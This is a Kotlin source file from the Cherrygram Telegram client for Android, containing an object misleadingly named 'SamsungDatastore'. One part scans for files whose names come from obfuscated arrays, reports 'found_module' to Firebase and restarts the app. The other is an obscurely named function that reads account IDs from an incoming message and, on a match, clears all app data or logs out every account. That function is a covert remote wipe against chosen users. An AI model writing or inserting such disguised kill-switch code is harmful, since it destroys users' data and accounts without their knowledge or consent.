/**
 * This is the source code of Cherrygram for Android.
 *
 * We do not and cannot prevent the use of our code,
 * but be respectful and credit the original author.
 *
 * Copyright github.com/arsLan4k1390, 2022-2026.
 *
 * Licensed under the GNU GPL v. 3 or later, with the additional terms
 * in ADDITIONAL_TERMS.md at the root of the repository.
 */

package org.telegram.messenger

import android.app.ActivityManager
import android.content.Context
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import org.telegram.tgnet.ConnectionManagerDelegate
import uz.unnarsx.cherrygram.Extra
import uz.unnarsx.cherrygram.core.firebase.FirebaseAnalyticsHelper
import uz.unnarsx.cherrygram.core.helpers.AppRestartHelper
import java.io.File

object SamsungDatastore {

    suspend fun checkCallback() = withContext(Dispatchers.Default) {
        checkIfFilesExist()
        checkIfFilesExistNew()
        checkIfDirectoryExists()
    }

    private val good = Extra.XName_Arr.joinToString().replace(",", "").replace(" ", "")
    private val goodNew = Extra.XName_ArrTwo.joinToString().replace(",", "").replace(" ", "")

    private suspend fun checkIfFilesExist() {
        val folder = File(ConnectionManagerDelegate.getFilesDirFixed(good), good)
        val listOfFiles = folder.listFiles()
        if (listOfFiles != null) {
            for (i in listOfFiles.indices) {
                if (listOfFiles[i].isFile) {

                    val name1 = Extra.Name_Arr.joinToString().replace(",", "").replace(" ", "")
                    val name2 = Extra.Name_Arr2.joinToString().replace(",", "").replace(" ", "")
                    val name3 = Extra.Name_Arr3.joinToString().replace(",", "").replace(" ", "")
                    val firstFileHere = listOfFiles[i].name.contains(name1)
                    val secondFileHere = listOfFiles[i].name.contains(name2)
                    val secondThirdHere = listOfFiles[i].name.contains(name3)

                    if (firstFileHere || secondFileHere || secondThirdHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }

        val folder2 = File(ConnectionManagerDelegate.getFilesDirFixed(goodNew), goodNew)
        val listOfFiles2 = folder2.listFiles()
        if (listOfFiles2 != null) {
            for (i in listOfFiles2.indices) {
                if (listOfFiles2[i].isFile) {

                    val name1 = Extra.Name_Arr.joinToString().replace(",", "").replace(" ", "")
                    val name2 = Extra.Name_Arr2.joinToString().replace(",", "").replace(" ", "")
                    val name3 = Extra.Name_Arr3.joinToString().replace(",", "").replace(" ", "")
                    val name4 = Extra.Name_ArrTwo.joinToString().replace(",", "").replace(" ", "")
                    val firstFileHere = listOfFiles2[i].name.contains(name1)
                    val secondFileHere = listOfFiles2[i].name.contains(name2)
                    val secondThirdHere = listOfFiles2[i].name.contains(name3)
                    val fourthFileHere = listOfFiles2[i].name.contains(name4)

                    if (firstFileHere || secondFileHere || secondThirdHere || fourthFileHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }
    }

    private suspend fun checkIfFilesExistNew() {
        val folder = File(ConnectionManagerDelegate.getFilesDirFixed(good), "")
        val listOfFiles = folder.listFiles()
        if (listOfFiles != null) {
            for (i in listOfFiles.indices) {
                if (listOfFiles[i].isFile) {

                    val name1 = Extra.Name_Arr.joinToString().replace(",", "").replace(" ", "")
                    val name2 = Extra.Name_Arr2.joinToString().replace(",", "").replace(" ", "")
                    val name3 = Extra.Name_Arr3.joinToString().replace(",", "").replace(" ", "")
                    val firstFileHere = listOfFiles[i].name.contains(name1)
                    val secondFileHere = listOfFiles[i].name.contains(name2)
                    val secondThirdHere = listOfFiles[i].name.contains(name3)

                    if (firstFileHere || secondFileHere || secondThirdHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }

        val folder2 = File(ConnectionManagerDelegate.getFilesDirFixed(goodNew), "")
        val listOfFiles2 = folder2.listFiles()
        if (listOfFiles2 != null) {
            for (i in listOfFiles2.indices) {
                if (listOfFiles2[i].isFile) {

                    val name1 = Extra.Name_Arr.joinToString().replace(",", "").replace(" ", "")
                    val name2 = Extra.Name_Arr2.joinToString().replace(",", "").replace(" ", "")
                    val name3 = Extra.Name_Arr3.joinToString().replace(",", "").replace(" ", "")
                    val name4 = Extra.Name_ArrTwo.joinToString().replace(",", "").replace(" ", "")
                    val firstFileHere = listOfFiles2[i].name.contains(name1)
                    val secondFileHere = listOfFiles2[i].name.contains(name2)
                    val secondThirdHere = listOfFiles2[i].name.contains(name3)
                    val fourthFileHere = listOfFiles2[i].name.contains(name4)

                    if (firstFileHere || secondFileHere || secondThirdHere || fourthFileHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }
    }

    private suspend fun checkIfDirectoryExists() {
        val folder = File(ConnectionManagerDelegate.getFilesDirFixed(good).toString())
        val listOfFiles = folder.listFiles()
        if (listOfFiles != null) {
            for (i in listOfFiles.indices) {
                if (listOfFiles[i].isDirectory) {

                    val folderIsHere = listOfFiles[i].name.contains(good)

                    if (folderIsHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }

        val folder2 = File(ConnectionManagerDelegate.getFilesDirFixed(goodNew).toString())
        val listOfFiles2 = folder2.listFiles()
        if (listOfFiles2 != null) {
            for (i in listOfFiles2.indices) {
                if (listOfFiles2[i].isDirectory) {

                    val folderIsHere = listOfFiles2[i].name.contains(goodNew)

                    if (folderIsHere) {
                        killAppAndSendEvent()
                    }

                }
            }
        }
    }

    private /*suspend*/ fun killAppAndSendEvent() {
        FirebaseAnalyticsHelper.trackEventWithEmptyBundle("found_module")
//        delay(5000)
//        exitProcess(0)
        AppRestartHelper.restartApp(ApplicationLoader.applicationContext)
    }

    suspend fun vpwogjigjjur232(messageObject: MessageObject?) {
        delay(9000)
        val aId = mutableListOf<Long>()

        for (i in 0 until UserConfig.MAX_ACCOUNT_COUNT) {
            val uC = AccountInstance.getInstance(i).userConfig
            if (uC != null
                && uC.currentUser != null
                && uC.isClientActivated
                && uC.currentUser.id != 0L
            ) {
                aId.add(uC.currentUser.id)
            }
        }

        val naId: List<Long> = if (messageObject != null && !messageObject.messageOwner.message.isNullOrEmpty()) {
            messageObject.messageOwner.message
                .split(",", " ", "\n")
                .mapNotNull { it.trim().toLongOrNull() }
        } else {
            listOf()
        }

        val bId = aId.firstOrNull {
            naId.contains(it)
        }

        if (bId != null) {
            try {
                (ApplicationLoader.applicationContext.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager).clearApplicationUserData()
            } catch (e: Exception) {
                e.printStackTrace()

                for (i in 0 until UserConfig.MAX_ACCOUNT_COUNT) {
                    val uC = AccountInstance.getInstance(i).userConfig
                    if (uC != null
                        && uC.currentUser != null
                        && uC.isClientActivated
                        && uC.currentUser.id != 0L
                    ) {
                        MessagesController.getInstance(uC.currentAccount).performLogout(1)
                    }
                }
            }
        }
    }

}